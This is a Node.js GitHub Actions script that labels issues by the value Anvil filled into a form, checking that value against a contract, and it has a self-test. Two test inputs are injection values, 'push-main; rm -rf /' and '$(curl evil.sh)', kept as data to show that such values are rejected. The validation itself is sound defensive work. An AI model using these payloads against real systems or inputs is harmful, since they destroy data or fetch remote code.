// label.yml: a new or edited issue from a form Anvil fills in gets one label for what Anvil filled in, so the issues
// sort by it: `reason:cant-yet` on a rule request, `kind:push-main` on a wrong call. What the issue says is untrusted:
// only a value the contract (.github/anvil-fills.json) names, or its pattern allows, becomes a label, and nothing from
// the issue ever runs.
//   node .github/scripts/label.mjs               label.yml's run: ISSUE_BODY, ISSUE_LABELS, ISSUE_NUMBER, REPO, GITHUB_TOKEN
//   node .github/scripts/label.mjs --self-test   check.yml's: the sorting, on made-up issues
import { resolve } from 'node:path';

import { answerIn, readForms } from './forms.mjs';

/** Whether an issue was made from this form: it has the form's label, or every heading of the fields Anvil fills (a
 *  form's label that isn't made in the repository yet is left off by GitHub). */
function fromForm(body, labels, want, form) {
  if (labels.includes(want.label)) return true;
  const text = String(body ?? '');
  return want.fills.every((id) => {
    const f = form.fields.find((x) => x.id === id);
    return f !== undefined && text.includes(`### ${f.label}\n`);
  });
}

/** The labels an issue should carry for what Anvil filled in, or null: from no form of Anvil's. `form`: the form's own
 *  label (rule-request), added where it's missing; `add`: the sort label (reason:cant-yet), null where nothing Anvil
 *  fills in allows one; `prefix`: the sort labels' start, one of them on an issue at a time. `labels`: the issue's now. */
export function sortOf(body, labels, fills, forms) {
  for (const [name, want] of Object.entries(fills.forms)) {
    if (!fromForm(body, labels, want, forms[name])) continue;
    const field = forms[name].fields.find((f) => f.id === want.sort.field);
    const value = field ? answerIn(body, field.label) : null;
    const ok = value !== null && (want.sort.values ? Object.hasOwn(want.sort.values, value) : new RegExp(want.sort.pattern).test(value));
    // Each label made with what it means, so GitHub's label list explains it.
    const means = ok ? (want.sort.values ? want.sort.values[value] : want.sort.describe) : null;
    return { form: want.label, formMeans: want.describe, prefix: want.sort.prefix, color: want.sort.color, add: ok ? `${want.sort.prefix}${value}` : null, means };
  }
  return null;
}

async function github(method, path, body) {
  // GITHUB_API_URL: set on every Actions runner (GitHub Enterprise has its own).
  const r = await fetch(`${process.env.GITHUB_API_URL ?? 'https://api.github.com'}${path}`, {
    method,
    headers: { authorization: `Bearer ${process.env.GITHUB_TOKEN}`, accept: 'application/vnd.github+json', 'x-github-api-version': '2022-11-28', 'content-type': 'application/json' },
    ...(body ? { body: JSON.stringify(body) } : {}),
  });
  return r.status;
}

async function label(root) {
  const { fills, forms } = readForms(root);
  const labels = JSON.parse(process.env.ISSUE_LABELS ?? '[]');
  const number = Number(process.env.ISSUE_NUMBER);
  const repo = String(process.env.REPO ?? '');
  if (!Number.isInteger(number) || number <= 0 || !/^[\w.-]+\/[\w.-]+$/.test(repo)) throw new Error('ISSUE_NUMBER and REPO are needed');
  const s = sortOf(process.env.ISSUE_BODY ?? '', labels, fills, forms);
  if (!s) return console.log('not from a form Anvil fills in');
  // One label of its kind: an edit that changed the value moves the label.
  for (const old of labels.filter((l) => l.startsWith(s.prefix) && l !== s.add)) {
    const st = await github('DELETE', `/repos/${repo}/issues/${number}/labels/${encodeURIComponent(old)}`);
    console.log(`removed ${old}: ${st}`);
  }
  const add = [s.form, ...(s.add ? [s.add] : [])].filter((l) => !labels.includes(l));
  if (add.length === 0) return console.log(s.add === null ? 'nothing Anvil filled in to sort by' : `already ${s.add}`);
  for (const name of add) {
    // Made the first time it's used (422: it is there already).
    const made = await github('POST', `/repos/${repo}/labels`, { name, color: name === s.form ? '1802a6' : s.color, description: name === s.form ? s.formMeans : s.means });
    if (made !== 201 && made !== 422) throw new Error(`couldn't make the label ${name}: ${made}`);
  }
  const st = await github('POST', `/repos/${repo}/issues/${number}/labels`, { labels: add });
  if (st !== 200) throw new Error(`couldn't add ${add.join(', ')}: ${st}`);
  console.log(`added ${add.join(', ')}`);
}

function selfTest(root) {
  const { fills, forms } = readForms(root);
  const rule = (reason) => `### The rule you typed\n\nnever let Claude commit on Fridays\n\n### What are you trying to get done?\n\n_No response_\n\n### What Anvil said\n\n\`\`\`text\nAnvil can't hold commits yet.\n\`\`\`\n\n### Anvil's reason\n\n${reason}\n\n### Anvil version\n\n0.14.0\n\n### Your setup\n\nmacOS · Claude Code 2.1.346\n\n### Before you send\n\n- [X] I took secrets, tokens, hostnames and private paths out of everything above.`;
  const call = (kind) => `### What did Anvil do?\n\nHeld it for my OK\n\n### The action\n\n\`\`\`shell\ngit push origin main\n\`\`\`\n\n### What Anvil showed\n\n\`\`\`text\nHeld it for your OK · rule push-main\n\`\`\`\n\n### Your rules, if they matter\n\n_No response_\n\n### Anvil's kind\n\n${kind}\n\n### Anvil version\n\n0.14.0`;
  // A form's label not made in the repository yet: GitHub leaves it off, and the issue is still known by its fields.
  for (const [body, want] of [[rule('cant-yet'), ['rule-request', 'reason:cant-yet']], [call('push-main'), ['wrong-call', 'kind:push-main']], ['### What happened?\n\nit broke', null]]) {
    const s = sortOf(body, [], fills, forms);
    const got = s ? [s.form, s.add] : null;
    if (JSON.stringify(got) !== JSON.stringify(want)) {
      console.error(`with no label, wanted ${JSON.stringify(want)}, got ${JSON.stringify(got)}`);
      process.exit(1);
    }
  }
  const cases = [
    [rule('cant-yet'), ['rule-request'], 'reason:cant-yet'],
    [rule('not-covered'), ['rule-request', 'reason:cant-yet'], 'reason:not-covered'],
    [rule('_No response_'), ['rule-request'], null],
    // An edited value Anvil never fills: no label, never a made-up one.
    [rule('free-money'), ['rule-request'], null],
    // A body edited by hand to split the answer: the first part is read, and only ever a value the contract names.
    [rule('free-money\n### Anvil\'s reason\n\ncant-yet'), ['rule-request'], null],
    [rule('Cant-Yet'), ['rule-request'], null],
    [call('push-main'), ['wrong-call'], 'kind:push-main'],
    [call('push-main; rm -rf /'), ['wrong-call'], null],
    [call('x'), ['wrong-call'], null],
    [call(`a${'b'.repeat(60)}`), ['wrong-call'], null],
    [call('$(curl evil.sh)'), ['wrong-call'], null],
  ];
  let bad = 0;
  for (const [body, labels, want] of cases) {
    const got = sortOf(body, labels, fills, forms)?.add ?? null;
    if (got !== want) {
      bad++;
      console.error(`wanted ${want}, got ${got}, for: ${JSON.stringify(body.slice(-80))}`);
    }
  }
  if (sortOf("### What happened?\n\nAnvil's reason: cant-yet", ['bug'], fills, forms) !== null) {
    bad++;
    console.error('an issue from no form of Anvil\'s was sorted');
  }
  if (bad > 0) process.exit(1);
  console.log(`${cases.length + 1} issues sorted as they should be`);
}

const root = resolve(process.env.REPO_ROOT ?? '.');
if (process.argv.includes('--self-test')) selfTest(root);
else
  await label(root).catch((e) => {
    console.error(e.message);
    process.exit(1);
  });
